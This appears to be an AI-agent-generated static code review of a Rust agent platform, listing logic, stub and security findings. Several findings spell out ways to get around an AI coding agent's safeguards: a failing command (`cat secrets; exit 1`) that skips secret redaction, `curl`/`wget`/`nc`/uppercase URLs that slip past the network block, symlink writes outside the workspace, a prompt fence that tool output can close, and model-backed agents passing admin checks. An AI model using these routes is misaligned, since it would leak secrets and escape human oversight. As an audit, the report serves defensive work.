# src/ line-by-line review — commit 54b82903

Every line of the root crate's `src/` at commit `54b82903` was assigned to a reviewer agent that read it in full,
looking for **lines that make no sense** (logic errors, dead code, swallowed errors, misleading comments, stubs,
copy-paste slips, security and concurrency defects) and for **can1357-style code**: reverse-engineer-grade
low-level code (unsafe/FFI, raw syscalls, magic constants, hand-rolled LLM-output parsers, oh-my-pi/pi lineage),
judged justified or unjustified. Each flagged line was then re-opened by an adversarial verifier that tried to refute it.

## Scope and method

- **Scope:** 990 files, 721,778 lines of `src/` (Rust plus two AGENTS.md files) in 118 chunks of ≤7,000 lines,
  plus a structural review of the 17,234-line generated fixture `src/company_os/operator_turn_routing_parity.json`.
  Reviewed from a frozen `git archive` snapshot, so uncommitted edits from other sessions are **not** included and
  line numbers refer to `54b82903`.
- **Readers:** chunks c001–c022 on Claude Opus 5.5; c023–c118 and the JSON fixture on Claude Sonnet 5 (switched after a usage limit).
- **Verifiers:** Claude Sonnet 5, one pass per chunk (batches of ≤40 findings), instructed to refute; verdicts are
  *confirmed* (verified by reading the code), *plausible* (likely, depends on runtime context) or *refuted*.
- **Not run:** no cargo build, clippy or tests (the disk had <2 GiB free). Findings are static-reading claims.
- **Coverage attestation:** every reader reported the last line it read per segment; 0 segment(s) fall short.

## Headline numbers

- Raw findings: **1,347** → confirmed **1,316**, plausible **4**, refuted **27**, unverified **0**.
- Kept (confirmed + plausible) by severity: high **223**, medium **486**, low **566**, info **45**.

| Category | Kept | High |
|---|---:|---:|
| logic-error | 384 | 89 |
| misleading | 238 | 9 |
| security | 138 | 52 |
| swallowed-error | 131 | 13 |
| dead-code | 127 | 7 |
| stub-or-fake | 106 | 44 |
| can1357-style | 57 | 0 |
| concurrency | 52 | 5 |
| copy-paste | 37 | 4 |
| magic-constant | 32 | 0 |
| slop | 18 | 0 |

Files with the most kept findings: `src/coder_assistant/tools.rs` (31), `src/main.rs` (27), `src/bin/personal_agent.rs` (26), `src/company_os/agent_channel.rs` (19), `src/company_os/company_memory_hybrid.rs` (19), `src/company_os/business_data.rs` (18), `src/autonomous_team.rs` (17), `src/investigation_tools.rs` (17), `src/batch_runner.rs` (16), `src/autocontext/agent_loop.rs` (13), `src/company_os/coding_worker_runtime.rs` (13), `src/auth.rs` (12), `src/company_os/admission_control.rs` (12), `src/company_os/agent_runs.rs` (12), `src/company_os/agents.rs` (12).

## Caveats

- **Sonnet readers under-report.** Opus chunks averaged 32.9 raw findings; Sonnet chunks averaged 6.4. On adjacent `company_os/` code the drop is
  from 15–39 per chunk (c008–c022) to 0–11 (c023–c072). Sonnet found more in the older top-level modules (c087–c118,
  up to 29 per chunk), so the gap is sharpest on the careful `company_os/` code. Treat c023–c118 as **lower recall**.
- **The verifier rarely disagreed:** it refuted 27 of 1,347 (2.0%). A single Sonnet pass
  that almost always agrees is weaker evidence than independent reproduction; reproduce high-severity items before fixing them.
  It also re-graded severity: high→medium 4, low→medium 49, medium→high 41, medium→info 1, medium→low 9.
- **Known-positive check:** before the run, a pattern scan planted 13 obvious stub/placeholder lines as seeds;
  readers flagged 11/13 (within ±50 lines). Missed: `src/investigation_engine.rs:526`, `src/reasoning_braid.rs:291`.
- **Independent spot check** (read by the orchestrating session, not an agent): six high findings re-read against the
  snapshot — `agent_core/transport.rs:75` + `loop_core.rs:225` (ids reset per parse, replay cache keyed by id),
  `company_skills/expression_pack.rs:133` (`end + 6` after a 5-byte `\n---\n`; its own test at :548 expects `"hello\n"`),
  `bin/hsm_longmemeval_agent_chat.rs:761` (`contains("SUPPORTED")` matches UNSUPPORTED), `http_governance.rs:262`
  (no `adapter_type IS NULL`, unlike `http_ops.rs:2292`), `cxo_insights.rs:555` (`f64::EPSILON` threshold),
  `memory_summaries.rs:14` (byte-offset slice). All six hold as described.

## High severity

- [src/agent_core/transport.rs:75](src/agent_core/transport.rs:75) — **logic-error**: Tool-call ids restart at tool_1 on every LLM response, but AgentLoop's replay guard (loop_core.rs:227/250) caches results in executed_tool_calls keyed by that id, so every later turn's tool_1/tool_2 is 'replayed' with the first turn's stale output instead of executing. Only the first turn's tools ever run in a live (non-resume) session.
  - verifier: parse_tool_calls_from_content (transport.rs:28-75) resets next_id=1 on every call, and both DirectTransport and ProxyTransport use it exclusively; loop_core.rs:220-224 keys executed_tool_calls solely by tool_call.id with no per-turn scoping, so a later turn's tool_1 replays the first turn's cached …
- [src/api/mod.rs:1032](src/api/mod.rs:1032) — **stub-or-fake**: council_propose builds a Proposal and then drops it: it is never stored in SharedState, queued, or passed to any council engine, yet the response reports accepted:true and 'submitted for council deliberation'. The read guard and _world are taken only to check the world exists.
  - verifier: council_propose (api/mod.rs:1011-1032) builds `proposal` and lets it drop at function end; it is never inserted into SharedState, a queue, or any council engine, yet returns accepted:true with 'submitted for council deliberation'.
- [src/auth.rs:514](src/auth.rs:514) — **logic-error**: PersistentAuthManager::load is called from teamd's #[tokio::main] async main, where Handle::try_current() is Ok and Handle::block_on panics ('Cannot start a runtime from within a runtime'), so teamd crashes on every start once api_keys.json exists; outside a runtime the Err branch silently discards all loaded keys and the next persist() overwrites the file. The comment above says try_write but th…
  - verifier: teamd.rs:92 calls PersistentAuthManager::load from inside #[tokio::main] async fn main (teamd.rs:60), so Handle::try_current() at auth.rs:508 returns Ok and the block_on at auth.rs:514 runs on an already-active runtime thread, which panics per Tokio's documented behavior.
- [src/autocontext/agent_loop.rs:479](src/autocontext/agent_loop.rs:479) — **logic-error**: pb is a fresh Playbook::new with success_count 0, so the update path always sets it to 1, and upsert_playbook then replaces the existing entry wholesale. Accumulated success_count, created_at, tags and related_skill_ids are wiped on every re-validation.
  - verifier: agent_loop.rs:451-484 confirmed exactly: pb is Playbook::new (success_count 0, fresh created_at/tags/related_skill_ids); on the existing-match branch pb.id is reassigned and pb.success_count+=1 always yields 1, then upsert_playbook (mod.rs:399-404 area, '*existing = playbook') replaces the whole re…
- [src/autocontext/agent_loop.rs:504](src/autocontext/agent_loop.rs:504) — **logic-error**: Each run creates a Hint with a fresh UUID, and hints are never deduplicated or pruned, so hints.json grows every tick. Once it passes MAX_KB_JSON_BYTES, atomic_write bails and every subsequent tick's save() returns Err.
  - verifier: agent_loop.rs:504 confirmed; only prune_playbooks() exists (agent_loop.rs:770), hints are never pruned or deduped, and storage.rs's atomic_write bails with Err once JSON exceeds MAX_KB_JSON_BYTES (8MiB, storage.rs:232-233) for either file, which propagates through save()'s `?` and permanently fails…
- [src/autocontext/mod.rs:399](src/autocontext/mod.rs:399) — **logic-error**: find_hints adds confidence*0.3 before the >0.1 relevance cutoff, and every persisted hint has confidence >= 0.5 (0.15 boost), so every stored hint matches every query with zero keyword overlap. The same applies to find_playbooks at line 383, where persisted playbooks have quality >= 0.65 (0.195 boost), so retrieve_context injects irrelevant hints and playbooks into every enhanced_agent prompt.
  - verifier: mod.rs:373-399 confirmed: find_playbooks/find_hints add quality*0.3+success*0.2 (playbooks) or confidence*0.3 (hints) before the >0.1 filter. Since curator_phase only persists winners (composite_score>=success_threshold, default 0.65) as playbooks and only success-branch hints (confidence>=0.7, see…
- [src/autocontext/storage.rs:101](src/autocontext/storage.rs:101) — **swallowed-error**: A parse failure only warns and starts with an empty list (hints do the same at line 111). The next tick's save() then atomically overwrites the corrupt-but-recoverable file with an empty one, losing all playbooks.
  - verifier: storage.rs:101 (and hints at 111) confirmed; a parse failure resets kb.playbooks/hints to an empty Vec with only a warn!, and since save() (called every tick via AutoContextLoop::save) unconditionally atomic_writes kb.playbooks/hints back to disk, the very next save silently overwrites the corrupt-…
- [src/autonomous_team.rs:1140](src/autonomous_team.rs:1140) — **swallowed-error**: Read and parse errors on brand_context.json silently fall back to the placeholder default brand ("MyProduct", "[target market]"). TeamOrchestrator::save then overwrites the tenant's real brand file with that default.
  - verifier: autonomous_team.rs:1140 confirmed; BrandContext::load falls back to Self::default() ("MyProduct"/"[target market]" placeholders, lines 1083-1084) on any read or parse failure, and TeamOrchestrator::save (line ~1798) unconditionally calls `self.brand.save(&self.home)`, so a transient failure to read…
- [src/autonomous_team.rs:1465](src/autonomous_team.rs:1465) — **swallowed-error**: A read or parse failure yields an empty store that still has path set, and the next save() rewrites campaigns.json as empty with a non-atomic std::fs::write. That silently destroys all campaigns.
  - verifier: autonomous_team.rs:1465 confirmed; CampaignStore::load falls back to an empty store that still carries `path: Some(path)`, and save() uses non-atomic `std::fs::write(path, json)` (line ~1478), so any transient read/parse failure followed by any orchestrator save (TeamOrchestrator::save calls campai…
- [src/batch_runner.rs:1121](src/batch_runner.rs:1121) — **stub-or-fake**: jury_pass_rate is a fixed function of tick, and skills_level_2_plus on line 1120 is hardcoded as 70% of promoted. Both are written into the per-tick experiment CSV next to measured values, even though the batch binary advertises 'real data for paper figures'.
  - verifier: Line 1121 is annotated '// Simulated improvement' for jury_pass_rate=f(tick) and line 1120 hardcodes skills_level_2_plus=0.7×promoted; both are written into the same per-tick CSV as measured fields while batch_experiment.rs:66 banners 'Generates real data for paper figures.'
- [src/batch_runner.rs:1217](src/batch_runner.rs:1217) — **logic-error**: The per-action replay context is cloned mid-loop, after actions 0..idx-1 of this tick were already applied, but replay_decision_score replays every recorded action of that tick from index 0. Earlier actions are applied twice in both the actual and counterfactual arms, so every bidding-action credit is computed on a corrupted world.
  - verifier: ctx.world=world.clone() at line 1217 snapshots the live world after actions 0..idx-1 of the tick were already applied via the non-idempotent apply_action (pushes a new HyperEdge each call), but replay_decision_score (1904-1931) replays the FULL tick's bidding_actions from index 0 onto that snapshot…
- [src/batch_runner.rs:2239](src/batch_runner.rs:2239) — **misleading**: Under this header, belief_convergence (0.5+0.4c), grpo_entropy (2.2-0.7c) and most of mean_reward are linear transforms of global_coherence, and their comments admit 'For now, use coherence as a proxy'. The exported metrics are therefore not independent measurements, yet mean_reward is documented as 'from actual bid outcomes'.
  - verifier: calculate_belief_convergence and calculate_grpo_entropy (2267-2308) are pure linear functions of global_coherence with comments admitting 'For now, use coherence as a proxy,' directly under the 'Real Metric Calculations (not simulated)' header (2239); calculate_mean_reward is documented as 'from ac…
- [src/bin/conductord.rs:158](src/bin/conductord.rs:158) — **security**: /submit_bid is unauthenticated, accepts any agent_id, and appends to an unbounded Vec that decide_internal later scans with an O(n²) Pareto pass. Any caller that can reach --bind can forge bids that are applied to the hypergraph, or exhaust memory.
  - verifier: submit_bid (156-160) has no authentication and pushes every bid into an unbounded Vec that decide_internal's pareto_frontier (316-334) later scans O(n²); any caller reaching --bind can forge bids applied to the hypergraph or exhaust memory — a real, unmitigated gap on a state-mutating endpoint.
- [src/bin/conductord.rs:192](src/bin/conductord.rs:192) — **swallowed-error**: The tick result is discarded, and the response still reports `ticked: true`. The same happens at line 221/229, so clients are told the world advanced when the /tick call failed.
  - verifier: tick_world's Result is dropped at line 192 (still returns `ticked: true` at line 196) and at line 221 (still returns `ticked: tick_after` at line 229 regardless of outcome), so callers are durably told the world advanced when the underlying tick call actually failed.
- [src/bin/conductord.rs:282](src/bin/conductord.rs:282) — **logic-error**: The GRPO reward is computed only from each bidder's self-reported objectives and is sent for every bid, chosen or not. Agents are rewarded for what they claim rather than for any observed outcome.
  - verifier: reward_from_bid (280-286) scores purely from bid.objectives — the bidder's own self-reported values — for every bid regardless of whether it was chosen (261-267), with no reference anywhere to apply_action's actual result, so the GRPO signal rewards claims rather than observed outcomes.
- [src/bin/hsm_a2a_adapter.rs:455](src/bin/hsm_a2a_adapter.rs:455) — **stub-or-fake**: heartbeat_tick builds acceptance_criteria, constraints (deadline, token budget, allowed_tools) and inputs, but delegate_task reads none of them. Hermes runs with only the objective, so the advertised tool, budget and deadline limits are never enforced.
  - verifier: heartbeat_tick assembles acceptance_criteria/constraints (deadline, token budget, allowed_tools)/inputs into delegate_params (447-461), but delegate_task (303-324) reads only delegation_id/task_id/trace_id/from_agent/to_agent/objective and forwards only `objective` to Hermes — none of the advertise…
- [src/bin/hsm_creds.rs:321](src/bin/hsm_creds.rs:321) — **security**: redact_file only rewrites `KEY=VALUE` lines, but it is also called for JSON-array imports (and again at line 346 for import-backup), so a JSON file's `"secret": "sk-..."` lines stay in plaintext while the CLI prints "(source redacted)". A JSON secret containing '=' (base64 padding) is instead rewritten as `..."secret": "<prefix>=[REDACTED]`, which leaks the prefix and corrupts the file; Vault::im…
  - verifier: Confirmed: redact_file (hsm_creds.rs:684-698) only does line-wise split_once('=') and is called for both .env and JSON-array imports (lines 321, 346); a JSON line with no '=' stays fully plaintext, one with '=' (e.g. base64 padding) is corrupted and partially leaked. Vault::import (vault.rs:239-244…
- [src/bin/hsm_diagnostic.rs:21](src/bin/hsm_diagnostic.rs:21) — **security**: The redaction heuristic misses `*_DATABASE_URL` (Company OS lane URLs carry `user:password@`) and `*_PASS`, such as HSM_VAULT_PASS and HSM_IMAP_PASS, so a support bundle that says values are redacted writes the DB passwords and the vault passphrase in plaintext. The readme says keys are only heuristically redacted, but the module doc says it does not include keys.
  - verifier: Confirmed should_redact_key (hsm_diagnostic.rs:21-29) misses *_DATABASE_URL (real values are postgres://user:pass@... per hsm_console.rs doc) and HSM_VAULT_PASS (doesn't contain PASSWORD/_KEY/CREDENTIAL) — both leak in plaintext. Minor inaccuracy: the cited HSM_IMAP_PASS doesn't exist; the real var…
- [src/bin/hsm_hil_eval.rs:310](src/bin/hsm_hil_eval.rs:310) — **logic-error**: When the nearest '{' before the needle opens an object that closes before the needle (e.g. `{"interaction":{"message":"x"},"status":"waiting_for_interaction"}` or prose after any `{...}`), `end < idx`, so the next iteration finds the same needle and the same brace, looping forever and pushing to `out` without bound. The prompt itself asks the model to emit this JSON, so an LLM reply can hang the …
  - verifier: Confirmed at src/bin/hsm_hil_eval.rs:310: when the brace found by rfind('{') closes before idx (end<idx), search_from=end+1 stays <= idx, so the same needle/brace are found again next iteration — a genuine infinite loop. Reachable via extract_elicitation_messages(text) on live model reply text (lin…
- [src/bin/hsm_longmemeval_agent_chat.rs:548](src/bin/hsm_longmemeval_agent_chat.rs:548) — **logic-error**: HTTP 5xx and body-stream errors are wrapped in `.context("parse agent-chat response")`, and anyhow's `to_string()` shows only that outer message. The reqwest 0.12 errors from `send()` print only "error sending request for url (...)" without their source, so no match ever fires and `--request-retries`/`--request-retry-sleep-secs` never retry.
  - verifier: read_json_response_limited wraps every failure (including the 5xx `bail!("HTTP {status}: ...")`) in `.context("parse agent-chat response")`, and anyhow's ContextError Display shows only that message, discarding the source; reqwest 0.12.28's own Error Display (checked in vendored source) also omits …
- [src/bin/hsm_longmemeval_agent_chat.rs:761](src/bin/hsm_longmemeval_agent_chat.rs:761) — **logic-error**: "UNSUPPORTED" contains the substring "SUPPORTED", so a verifier reply of UNSUPPORTED never replaces the answer with "information is insufficient" and `--with-verifier` does nothing in the CoT path. The sibling `hsm_longmemeval.rs:462` uses `starts_with("SUPPORTED")`, so the doc claim that this "matches `--with-verifier`" is false.
  - verifier: "UNSUPPORTED".to_ascii_uppercase() still contains the substring "SUPPORTED", so !contains(...) is false and cot_reply is never replaced; sibling hsm_longmemeval.rs:462 correctly uses starts_with("SUPPORTED") instead. Verified verbatim at line 761.
- [src/bin/hsm_longmemeval_agent_chat.rs:868](src/bin/hsm_longmemeval_agent_chat.rs:868) — **logic-error**: This is the same substring bug in the replay path. An UNSUPPORTED verdict passes the check, so the verifier never downgrades a hypothesis.
  - verifier: Identical substring bug reproduced verbatim at line 868 in the replay path; a verifier reply of "UNSUPPORTED" satisfies contains("SUPPORTED") so hypothesis is never downgraded.
- [src/bin/hypergraphd.rs:157](src/bin/hypergraphd.rs:157) — **swallowed-error**: Any `load_world` failure (a corrupt bincode file, or `world_state.bincode` over the 16 MiB cap) is silently replaced by a fresh world. The next tick, action or chat then overwrites the persisted state via `persist_world_with_vault`, which loses the existing world.
  - verifier: load_world (lines 337-338) returns Err on any read/size-cap/bincode-deserialize failure, and main's `.unwrap_or_else(|_| ...)` at line 157 silently substitutes a fresh empty world with zero warning printed; the next persist_world_with_vault call then overwrites the corrupt file with that empty worl…
- [src/bin/ouroboros_gate.rs:138](src/bin/ouroboros_gate.rs:138) — **logic-error**: `PolicyDecision::ReviewRequired` is counted as allowing execution, so the gate can print `approved: true` for an action that policy said needs review. That approval rests only on the CLI-supplied council confidence.
  - verifier: PolicyDecision has Allow/ReviewRequired/Deny; `!matches!(policy.decision, PolicyDecision::Deny)` is true for ReviewRequired, so should_approve can return true purely off council_confidence/evidence_coverage thresholds even when policy explicitly flagged the action for review.
- [src/bin/personal_agent.rs:554](src/bin/personal_agent.rs:554) — **concurrency**: The heartbeat holds the agent Mutex (line 508) and the shared intelligence Mutex across many Postgres awaits (build_snapshot, evaluate_policy, check_direction_alignment, query_dri_memory_context, persist/sync). That blocks gateway message handling and the embedded console handlers that share the intelligence layer for the whole DB round-trip chain.
  - verifier: Both `ag` (agent Mutex guard) and `il` (intelligence Mutex guard) are held across build_snapshot, evaluate_policy, check_direction_alignment, query_dri_memory_context, persist_signals, sync_paperclip_goals/dris and ag.save() — all awaited Postgres round trips within one 60s tick — while the gateway…
- [src/bin/personal_agent.rs:779](src/bin/personal_agent.rs:779) — **logic-error**: At stdin EOF (Ctrl-D, piped input, or </dev/null), next_line() returns Ok(None), which becomes "" and hits the `"" => continue` arm. The loop then spins at 100% CPU and never exits or saves.
  - verifier: lines.next_line() returns Ok(None) at EOF; line_result?.unwrap_or_default() yields "", hitting the "" => continue arm inside `loop { tokio::select! {...} }`, and next_line() resolves immediately again at EOF, producing a tight non-yielding spin with no exit path.
- [src/bin/personal_agent.rs:957](src/bin/personal_agent.rs:957) — **stub-or-fake**: `hsmii config set` prints that it is setting the value and then does nothing (`// TODO: Implement config setting`). The user is told a configuration change happened when it did not.
  - verifier: Code at line 957 is exactly `println!("Setting {} = {}", key, value); // TODO: Implement config setting` — no actual state mutation occurs; classic claimed-but-undelivered.
- [src/bin/personal_agent.rs:2051](src/bin/personal_agent.rs:2051) — **stub-or-fake**: Every `/model <name>` arm only rewrites the display string `state.model` and prints "✓ Switched to ...", but the agent's `llm` is never changed. Later messages still go to the original model, and the ANTHROPIC/OPENAI/MOONSHOT key hints in format_model_list are not wired to anything.
  - verifier: Every /model arm only assigns state.model (a TUI display string); the live LLM handle (agent.llm, set once at TUI startup from agent.lock().await.llm.model()) is never touched by any /model arm, confirmed via grep of `.llm` writes.
- [src/bin/teamd.rs:92](src/bin/teamd.rs:92) — **concurrency**: This runs inside `#[tokio::main] async fn main`, and PersistentAuthManager::load (src/auth.rs:514) calls `Handle::try_current()` then `handle.block_on(...)`, which panics when called from an async context. Once any tenant has registered and api_keys.json exists, teamd panics on every restart.
  - verifier: main is #[tokio::main] async fn main(); PersistentAuthManager::load (auth.rs:500-520) calls Handle::try_current() then handle.block_on(...) while already running inside that same runtime's async context, which Tokio documents as always panicking. Triggers whenever api_keys.json exists.
- [src/bin/teamd.rs:153](src/bin/teamd.rs:153) — **security**: Tenant registration is public, and register_tenant takes the plan from the request body. Any unauthenticated caller can create tenants and give themselves `enterprise` with an admin key.
  - verifier: register_tenant is mounted only on public_routes (no route_layer auth), and req.plan ("enterprise" accepted) plus an admin-permission key (Read+Write+Admin) are both attacker-controlled with zero authentication — a genuine unauthenticated privilege-escalation/tenant-flooding vulnerability, raised f…
- [src/coder_assistant/plugin_lifecycle.rs:181](src/coder_assistant/plugin_lifecycle.rs:181) — **logic-error**: The checksum is computed over the whole manifest file, which itself contains the `checksum_sha256` value, so a manifest can essentially never match its own hash. Every signed manifest fails, and because list_manifests aborts on the first error and ToolRegistry::with_enabled_plugins_from_env only warns, one signed manifest silently disables all plugins; only the unsigned path (allow_unsigned) can …
  - verifier: verify_checksum hashes the raw file bytes (fs::read) which include the manifest's own checksum_sha256 field, so a correctly-signed file can never reproduce its own hash; no tool in the repo computes the checksum over a canonical form excluding that field. list_manifests_inner uses `?` inside the re…
- [src/coder_assistant/tools.rs:144](src/coder_assistant/tools.rs:144) — **logic-error**: sanitize_output matches suspicious markers by plain substring, and deny_secret_echo defaults to true. So any output containing "task-", "risk-", "disk-" or "desk-" (an ls listing, a source file, a log) is rejected as an exfiltration attempt. Benign reads and commands fail with SecurityViolation.
  - verifier: suspicious_markers matching is plain sanitized.contains(marker) (tools.rs:1030) and deny_secret_echo defaults true (line 106), so marker "sk-" (line 144) fires on any "task-"/"risk-"/"disk-"/"desk-" substring, rejecting benign output with SecurityViolation.
- [src/coder_assistant/tools.rs:191](src/coder_assistant/tools.rs:191) — **security**: SandboxMode::Observe is documented as read-only for low-trust agents, but nothing enforces it: write, edit and bash are all allowed. Bash also runs without the macOS sandbox because should_use_native_macos_sandbox only matches WorkspaceWrite, so the lowest-trust mode gets the least-confined bash.
  - verifier: enforce_tool_policy's bash arm special-cases only CapabilityWasm (line 496); write/edit have no sandbox_mode gate anywhere, and should_use_native_macos_sandbox matches only WorkspaceWrite (line 1244-1249), so Observe mode allows unrestricted write/edit/bash with no OS sandbox despite the "(read-onl…
- [src/coder_assistant/tools.rs:563](src/coder_assistant/tools.rs:563) — **stub-or-fake**: The Ouroboros gate builds a synthetic EvidenceBundle whose counts (1/1/1) and coverage 1.0 exactly equal EvidenceRequirements::default() minimums, so evidence_validation.ok is always true. The evidence contract check in the gate cannot fail.
  - verifier: The synthetic EvidenceBundle (tools.rs:550-564) sets tool_calls.len()==1, evidence_chain_count/claim_count/evidence_count==1, coverage==1.0, exactly matching EvidenceRequirements::default()'s minimums (phase4_evidence_contract.rs:32-36); validate() only fails on strict '<', so evidence_validation.o…
- [src/coder_assistant/tools.rs:1439](src/coder_assistant/tools.rs:1439) — **security**: sanitize_output (marker detection, env-secret redaction, deny_secret_echo) runs only on Ok results; a failing command carries its full stdout/stderr in CommandFailed.stderr, and agent_loop sends `Error: {e}` back to the model unredacted. So `cat secrets; exit 1` bypasses the exfiltration policy, and non-2xx MCP bodies (line 823-826) do too.
  - verifier: sanitize_output runs only in the Ok(output) branch (tools.rs:344); the Err(err) branch (line 379-390) never sanitizes, so CommandFailed{stderr} (line 1439) and non-2xx MCP bodies (lines 819-825) reach agent_loop.rs:388's format!("Error: {}", e) unredacted.
- [src/coder_assistant/tools.rs:1603](src/coder_assistant/tools.rs:1603) — **security**: resolve_writable_workspace_path checks only the canonicalized parent and returns the non-canonical candidate, and tokio::fs::write then follows it; if the final component is an existing symlink (for example one committed in a cloned repo) pointing to ~/.ssh/authorized_keys, the write lands outside the workspace. The edit tool canonicalizes and is safe; the write tool is not.
  - verifier: resolve_writable_workspace_path canonicalizes only candidate.parent() and returns the raw, non-canonical candidate (tools.rs:1601-1603); execute_write hands this straight to tokio::fs::write with no O_NOFOLLOW, whereas execute_edit uses resolve_existing_workspace_path, which canonicalizes the full …
- [src/coder_assistant/tools.rs:1810](src/coder_assistant/tools.rs:1810) — **security**: The bash network boundary only recognizes lowercase http:// or https:// tokens, so `curl example.com`, `wget host/x`, `nc`, `ssh`, `git clone git@...` or `HTTPS://` pass block_network_for_bash. Only the macOS WorkspaceWrite sandbox actually denies network, so on Linux the default-deny egress promise ('Safety baseline: deny network by default') is not delivered.
  - verifier: parse_host_from_token only strips lowercase "https://"/"http://" (tools.rs:1808-1811), and enforce_network_boundary returns Ok(()) whenever extract_network_hosts is empty (line 725-726), so `curl example.com`, `HTTPS://`, or `git@host:` bypass the check entirely; only the macOS WorkspaceWrite sandb…
- [src/company_os/admission_control.rs:1135](src/company_os/admission_control.rs:1135) — **security**: The admin check matches on display name only and leaves out the `adapter_type IS NULL` guard that sibling checks add for review finding AG-3 (http_ops.rs:2292, work_package_api.rs:305). So a model-backed agent with role admin, or an agent_binding token whose label equals an admin's name (the collision the break-glass regression test refuses), can change the kill switch and budgets and hold, relea…
  - verifier: admission_control.rs:1135's admin EXISTS query lacks `adapter_type IS NULL`; the sibling checks it should mirror (http_ops.rs:2292, work_package_api.rs:305) add that clause explicitly, with an adjoining comment there naming this exact gap as review finding AG-3 (model-backed agents must never satis…
- [src/company_os/adoption_packets.rs:444](src/company_os/adoption_packets.rs:444) — **logic-error**: PacketError::EmptyChecks displays "packet must contain at least one check", which does not contain "checks". This assertion therefore fails, and the test is red whenever it runs.
  - verifier: PacketError::EmptyChecks Display text is 'packet must contain at least one check' (singular, line 30), which does not contain the substring 'checks'; this plain `#[test]` with no `#[ignore]` therefore panics deterministically whenever it runs, so it is a currently-broken test, not a hypothetical on…
- [src/company_os/agent_channel.rs:1397](src/company_os/agent_channel.rs:1397) — **logic-error**: A delayed message keeps the sequence it was given at send time, but reads filter on `sequence > after_seq`. A reader that has already seen a later immediate message, such as agent_channel_tool's `read` with its after_seq cursor, never receives the delayed message once it becomes due, so the message is silently lost (the tests only ever re-read from -1).
  - verifier: read_since (line 1397-1398) filters `sequence > $3 AND deliver_at <= clock_timestamp()`, but sequence is allocated at send time (line ~1249 UPDATE next_seq) before deliver_at is applied, so a delayed message's sequence is already behind a cursor that saw later immediate messages. The only test (an_…
- [src/company_os/agent_definitions.rs:86](src/company_os/agent_definitions.rs:86) — **dead-code**: The markdown agent-definition parser and all of its types have no callers outside this file's own tests (checked src/, crates/, tests/, benches/). Yet config/company-os-truth.json and COMPLETE_COMPANY_OS.md advertise it as how markdown agents are defined, so the capability is claimed but no runtime path loads definitions.
  - verifier: parse_agent_definition_markdown/CompanyAgentDefinition have zero callers outside this file's own #[cfg(test)] module across the snapshot src/ and the live repo's crates/tests/benches (grep found none), yet config/company-os-truth.json:159 and docs/company-os/COMPLETE_COMPANY_OS.md:239 both cite age…
- [src/company_os/agent_hooks.rs:370](src/company_os/agent_hooks.rs:370) — **logic-error**: A budget of 0 (or a negative budget, which agents.rs PATCH allows) is treated as "no cap", so every later check is skipped with `cap > 0`. admission_control.rs:170 treats Some(0) as a hard limit (spend >= 0 means exhausted), so an operator who sets 0 to freeze an agent's spend blocks its runs but still lets unlimited cost-incurring tool calls through here.
  - verifier: admission_control.rs:170 treats agent_monthly_budget_cents=Some(0) as always-exhausted, while agent_hooks.rs:370's cap=0 (unset or PATCH-zeroed, and agents.rs opt_i32_patch at line 1087 accepts any integer incl. 0/negative) skips both cap>0 checks at lines 374/389, admitting unlimited cost-incurrin…
- [src/company_os/agent_hooks.rs:610](src/company_os/agent_hooks.rs:610) — **security**: The receipt handler finds the matching admission, and the existing receipt at line 562, by company, task and call_id only, never by actor. Any principal with SCOPE_TOOLS can write the immutable terminal receipt for another agent's admitted call, which also locks the real agent out with "different immutable receipt".
  - verifier: Both the existing-receipt query (line 566) and the admission-match query (line 610) key only on company_id+task_id+call_id, never actor, and unlike post_admission (which checks lease.checked_out_by==actor), post_receipt performs no lease/ownership check at all. Any principal holding a SCOPE_TOOLS-d…
- [src/company_os/agent_runs.rs:2728](src/company_os/agent_runs.rs:2728) — **swallowed-error**: The task_created governance INSERT runs inside the open transaction and its error is discarded; in Postgres a failed statement aborts the transaction, and the later tx.commit() quietly becomes a ROLLBACK without returning an error. The handler then returns 201 with a task row and a feedback binding that were never persisted.
  - verifier: The governance INSERT at agent_runs.rs:2728 runs inside `tx`, and Postgres aborts the whole transaction on a failed statement; the unconditional `tx.commit().await` at line 2745 then succeeds (server processes COMMIT-after-abort as an implicit ROLLBACK) because the failure was swallowed by `let _ =…
- [src/company_os/agent_transport_adapter.rs:1206](src/company_os/agent_transport_adapter.rs:1206) — **security**: The non-overlapping replace does not neutralize a run of four `<`: `<<<<end retrieved:tool_result>>>` becomes `<​<<<end retrieved:tool_result>>>`, which still contains the literal close marker (verified with the same replace in Python). Fetched tool output can therefore close its own fence, contrary to the comment at 1200-1201; the TS twin `neutralizeFenceMarkers` has the same flaw.
  - verifier: Verified with a literal replay of Rust's non-overlapping replace semantics in Python: "<<<<end retrieved:tool_result>>>".replace("<<<","<​<<") yields '<​<<<end retrieved:tool_result>>>', which contains the literal close marker. The TS twin at web/company-console/app/lib/prompt-data-fence.ts:66 uses…
- [src/company_os/agents.rs:1300](src/company_os/agents.rs:1300) — **logic-error**: The last-owner guard here and the counts at 1301-1305 and 1467-1471 ignore `adapter_type`, but authorize_agent_lifecycle_tx grants authority only when `adapter_type IS NULL` (finding AG-3). The last human owner can therefore demote or delete themselves while a model-backed 'admin' exists, or can have an adapter_type set without any check, which locks every human out of workforce lifecycle changes.
  - verifier: authorize_agent_lifecycle_tx (line 152) requires adapter_type IS NULL to grant owner/admin authority, but the last-owner counts at both patch_agent (1300-1305) and delete_agent (1467-1471) count `status='active' AND role IN (owner,admin)` with no adapter_type filter, so a model-backed 'admin' satis…
- [src/company_os/agents.rs:1962](src/company_os/agents.rs:1962) — **security**: The task is loaded by id alone with no company binding and no require_company_read_principal check. The response returns shared and agent memory, context notes, and the agent's adapter_config. The tenant-isolation inventory marks `tasks` and `company_agents` as structural_only (no RLS), so any transport-authenticated caller with a task UUID can read another company's context; operator-thread and …
  - verifier: get_task_llm_context (1962) loads the task by `WHERE id = $1` alone -- no company_id path param, no headers/admission parameter of any kind, unlike every other read handler in this file that uses require_company_read_principal. config/company-os-tenant-isolation-inventory.v1.json confirms both `tas…
- [src/company_os/agents.rs:2000](src/company_os/agents.rs:2000) — **logic-error**: `query_scalar(...).fetch_optional` typed `Option<String>` decodes the column as `String`, and sqlx 0.8.6 `PgValueRef::as_str` returns UnexpectedNullError on NULL. `companies.context_markdown` is nullable with no default, so GET /tasks/:id/llm-context returns 500 for any company without context markdown, which also breaks company_tool_http's company resolution through this endpoint.
  - verifier: Type inference forces O=String here (not Option<String>) since fetch_optional's Option<O> unifies with the let-binding's Option<String>; a NULL context_markdown on an existing company row will fail to decode as a plain String and the map_err path returns 500. Contrast with line 401's correct Option…
